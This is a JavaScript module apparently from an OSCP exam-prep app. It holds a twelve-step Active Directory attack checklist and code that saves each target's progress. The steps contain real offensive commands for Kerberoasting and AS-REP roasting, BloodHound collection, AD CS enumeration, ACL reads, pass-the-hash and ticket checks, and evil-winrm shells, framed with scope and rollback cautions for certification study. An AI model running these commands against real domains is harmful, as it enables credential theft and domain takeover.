/* ===== AD winning steps — step data + stored progress =====
   Standalone desk VIEW gone (29 Nov 2026 size cut) — see the AD hub header.
   The AD tools (fast path, edge planner,
   credential/Rubeus routers, failure decoder, toolbox) still live in
   the adStrategyView section of the template. This file keeps only
   the step data, the storage, the backup/restore hooks and the handle
   the hub calls. No DOM, no switchView wrapper. */
(function(){
 'use strict';
 if(window.__OSCP_AD_WIN_STEPS__)return;
 window.__OSCP_AD_WIN_STEPS__=true;
 const STEPS=[
  {id:'context',title:'1. DC / DNS / time / scope baseline',why:'Kerberos and LDAP errors are meaningless until the controller, route, FQDN and time context are correct. If no credentials exist, enumerate anonymously only where allowed.',cmd:[
   'export DOMAIN="domain.local"',
   'export DC="dc01.domain.local"',
   'export DC_IP="10.10.10.10"',
   'getent hosts "$DC"',
   'dig @"$DC_IP" _ldap._tcp.dc._msdcs."$DOMAIN" SRV +short',
   'date -u',
   'nmap -Pn -n -p 53,88,135,139,389,445,464,636,3268,3389,5985,5986 "$DC_IP" -oA ad-dc-baseline'
  ].join('\n'),anchor:'ref-9-0a-issued-domain-credential-first-ten-minutes'},
  {id:'initial',title:'2. Prove the starting identity or anonymous access',why:'Issued username/password, a validated hash/ticket, anonymous SMB/LDAP or a domain-joined shell are different starting points. Do not infer authorization or spray passwords.',cmd:[
   'export AUTH_USER="issued.user"',
   'export AUTH_PASS="replace-with-issued-secret"',
   'nxc smb "$DC_IP" -u "$AUTH_USER" -p "$AUTH_PASS" -d "$DOMAIN"',
   'nxc ldap "$DC_IP" -u "$AUTH_USER" -p "$AUTH_PASS" -d "$DOMAIN"',
   '# No credentials? Test only permitted anonymous exposure:',
   'smbclient -L "//$DC_IP/" -N'
  ].join('\n'),anchor:'ref-9-0a-issued-domain-credential-first-ten-minutes'},
  {id:'visibility',title:'3. Shares, users, groups and reachable member hosts',why:'Read permissions and actual host access before choosing a technique; an authenticated [+] is not administrative execution.',cmd:[
   'nxc smb "$DC_IP" -u "$AUTH_USER" -p "$AUTH_PASS" -d "$DOMAIN" --shares',
   'nxc ldap "$DC_IP" -u "$AUTH_USER" -p "$AUTH_PASS" -d "$DOMAIN" --users',
   'nxc ldap "$DC_IP" -u "$AUTH_USER" -p "$AUTH_PASS" -d "$DOMAIN" --groups',
   '[ -n "$MEMBER_IP" ] && nxc smb "$MEMBER_IP" -u "$AUTH_USER" -p "$AUTH_PASS" -d "$DOMAIN" --shares  # only after learning a member host'
  ].join('\n'),anchor:'ref-9-1-ad-attack-flow-overview'},
  {id:'kerberos',title:'4. Targeted Kerberos opportunities',why:'Request tickets only for discovered user/SPN candidates. AS-REP material requires pre-authentication disabled; PREAUTH_REQUIRED is not a roastable hash.',cmd:[
   'impacket-GetUserSPNs "$DOMAIN/$AUTH_USER" -dc-ip "$DC_IP" -request -outputfile kerberoast.txt',
   '# After confirming actual usernames (loot/valid-users.txt):',
   'impacket-GetNPUsers "$DOMAIN/" -dc-ip "$DC_IP" -no-pass -usersfile loot/valid-users.txt -request -outputfile asrep.txt',
   '# Save material; offline cracking is conditional on an actual suitable hash.'
  ].join('\n'),anchor:'ref-9-4-kerberos-attacks'},
  {id:'graph',title:'5. BloodHound: collect → inspect controlled edges',why:'Collect the graph under your current real identity; start at your controlled principal, then validate each promising outgoing edge manually.',cmd:[
   'bloodhound-ce-python -u "$AUTH_USER" -p "$AUTH_PASS" -d "$DOMAIN" -dc "$DC" -ns "$DC_IP" -c All --zip',
   '# DNS/DC discovery unreliable? Use -dc "$DC_IP" instead of -dc "$DC".',
   '# Import the ZIP to your local BloodHound CE instance.',
   '# Examine current principal → group/computer/object control, not generic shortest paths.'
  ].join('\n'),anchor:'ref-9-6-ad-attack-path-methodology-build-the-graph-don-t-just-run-tools'},
  {id:'certs',title:'6. AD CS only when CA/template exists',why:'An ESC label is a hypothesis. Check CA presence, enabled template, effective enrollment permissions, target identity and authentication prerequisites.',cmd:[
   'certipy find -u "$AUTH_USER@$DOMAIN" -p "$AUTH_PASS" -dc-ip "$DC_IP" -enabled -vulnerable -stdout | tee loot/ad/certipy-find.txt',
   '# No CA, no actionable enrollment/control, or missing prerequisite? Park this branch.',
   '# Re-check local certipy --help if installed syntax differs.'
  ].join('\n'),anchor:'ref-9-7-ad-cs-esc1-esc17-decision-tree'},
  {id:'control',title:'7. Prove actual ACL/group/object control',why:'An edge does not grant an instant shell. Identify source principal, target object, exact right, effective context and a reversible plan.',cmd:[
   '# Record a real graph edge first: SOURCE_PRINCIPAL → EDGE_TARGET and right.',
   'bloodyAD -H "$DC" -i "$DC_IP" -d "$DOMAIN" -u "$AUTH_USER" -p "$AUTH_PASS" get object "$EDGE_TARGET" --attr sAMAccountName,userAccountControl,servicePrincipalName',
   '# DACL/owner read operations where that edge warrants them:',
   'impacket-dacledit -action read -principal "$SOURCE_PRINCIPAL" -target "$EDGE_TARGET" -dc-ip "$DC_IP" "$DOMAIN/$AUTH_USER"',
   '# Save current group members/owner/DACL before a write.'
  ].join('\n'),anchor:'ref-9-10-acl-dacl-abuse'},
  {id:'material',title:'8. Credential material → one justified protocol',why:'Password, NTLM hash, ccache, certificate and SSH key are not interchangeable. Prove authentication separately from admin rights and interactive access.',cmd:[
   'nxc smb "$TARGET_HOST" -u "$AUTH_USER" -p "$AUTH_PASS" -d "$DOMAIN"',
   '[ -n "$NT_HASH" ] && nxc smb "$TARGET_HOST" -u "$AUTH_USER" -H "$NT_HASH" -d "$DOMAIN"  # hash in hand only',
   '[ -n "$KRB5CCNAME" ] && nxc smb "$TARGET_HOST" -u "$AUTH_USER" -k -d "$DOMAIN"  # ticket in hand only (check klist first)',
   '# Only check WinRM/RDP/SMB exec when the service AND logon rights have been demonstrated.'
  ].join('\n'),anchor:'ref-9-6c-v19-credential-material-router'},
  {id:'edge',title:'9. Execute ONE validated edge; prove result and rollback',why:'Use the minimum change after saving pre-state. A graph label or tool success is not the resulting privilege: re-read the object, refresh the session and verify.',cmd:[
   '# Select the exact supported edge in the BloodHound execution desk.',
   '# BEFORE: source principal, exact object, current state, required right, backup.',
   '# ACTION: minimum justified mutation (if any), no blind password resets.',
   '# AFTER: verify resulting rights/access and restore any temporary change.',
   '# Open the detailed edge planner rather than guessing a generic write command.'
  ].join('\n'),anchor:'ref-9-6b-v19-bloodhound-edge-execution-desk'},
  {id:'member',title:'10. Prove one member-host shell or admin access',why:'A successful SMB bind is not a shell. Prefer an in-scope member host with proven logon/exec rights, then baseline the actual token.',cmd:[
   'nxc smb "$MEMBER_IP" -u "$AUTH_USER" -p "$AUTH_PASS" -d "$DOMAIN"',
   'nxc winrm "$MEMBER_IP" -u "$AUTH_USER" -p "$AUTH_PASS" -d "$DOMAIN"',
   '# When WinRM rights are proven:',
   'evil-winrm -i "$MEMBER_IP" -u "$AUTH_USER" -p "$AUTH_PASS"',
   '# At every new shell: whoami /all ; hostname ; ipconfig /all'
  ].join('\n'),anchor:'ref-9-11-lateral-movement-in-ad'},
  {id:'pivot',title:'11. New identity / shell → local privesc → re-collect',why:'Every new token, hash, ticket, certificate, route or privileged session may open a different edge. Do Windows local privesc where necessary, then recollect graph and rights.',cmd:[
   '# On new Windows shell:',
   'whoami /all',
   'cmdkey /list',
   'netstat -ano',
   '# Then open the unified privesc desk: services, tasks, token, secrets, SYSTEM.',
   '# Re-collect BloodHound / AD CS with new effective credentials.'
  ].join('\n'),anchor:'ref-13-0-v16-windows-post-shell-workflow'},
  {id:'finish',title:'12. Domain objective → bank proof → record reproduction',why:'Only claim the objective actually proven. Preserve interactive proof, host/IP, principal/privilege, reversible changes, commands and evidence before moving on.',cmd:[
   'whoami /all',
   'hostname',
   'ipconfig /all',
   '# Read local.txt/proof.txt from its original location in your interactive target shell.',
   '# Submit exact proof in the exam panel, save screenshot with target IP, and record full path.',
   '# Do not assume a BloodHound path alone means domain compromise.',
   '# On the target Windows shell; Kali-side: save screenshot + proof path.',
  ].join('\n'),anchor:'ref-9-9-domain-compromise-final-steps'}
 ];
 let progress=safeStoredRecord(STORE+'adWinningSteps',{});
 let saveTimer=0;
 /* R2-492: debounce progress-tick saves (~300 ms); a tick alone does not mark the session dirty. flush() writes immediately (restore verify). */
 function save(){clearTimeout(saveTimer);saveTimer=setTimeout(()=>{safeStoreSet(STORE+'adWinningSteps',JSON.stringify(progress))},300)}
 save.flush=function(){clearTimeout(saveTimer);safeStoreSet(STORE+'adWinningSteps',JSON.stringify(progress))};
 /* No standalone 12-step view anymore: the AD hub renders these steps
    and re-renders itself after setStep. Kept as a no-op so handle.render
    callers keep working. */
 function render(){}
 const originalSession=sessionPayload;
 sessionPayload=function(includeSecrets=false){const o=originalSession(includeSecrets);o.adWinningSteps=progress;return o;};
 const originalRestore=restoreV9Payload;
 restoreV9Payload=function(o){
  if(o?.adWinningSteps&&typeof o.adWinningSteps==='object'&&!Array.isArray(o.adWinningSteps)){const known=new Set(STEPS.map(s=>s.id));progress={};for(const [t,steps] of Object.entries(o.adWinningSteps)){if(!steps||typeof steps!=='object')continue;const clean={};for(const k of Object.keys(steps))if(known.has(k))clean[k]=!!steps[k];progress[t]=clean}}
  originalRestore(o);save();
 };
 try{V16_SELF_TESTS.push(
  ['AD winning steps complete',()=>[STEPS.length===12&&STEPS.every(s=>['id','title','why','cmd','anchor'].every(k=>String(s[k]||'').trim())),'12 AD phases']],
  ['AD winning-step backup',()=>[sessionPayload(false).adWinningSteps===progress,'per-target state included']]
 );}catch(e){}
 /* Unified AD hub reads/writes AD progress through this handle.
    No new storage key: progress still lives in STORE+'adWinningSteps'. */
 window.OSCP_AD_WINNING_STEPS={steps:STEPS,render:render,
  getState:()=>progress,
  setStep:(target,step,val)=>{if(!target||target==='__unassigned__'){if(typeof toast==='function')toast('Select a target first');return}progress[target]=progress[target]||{};progress[target][step]=!!val;save()},
  save:save};
})();
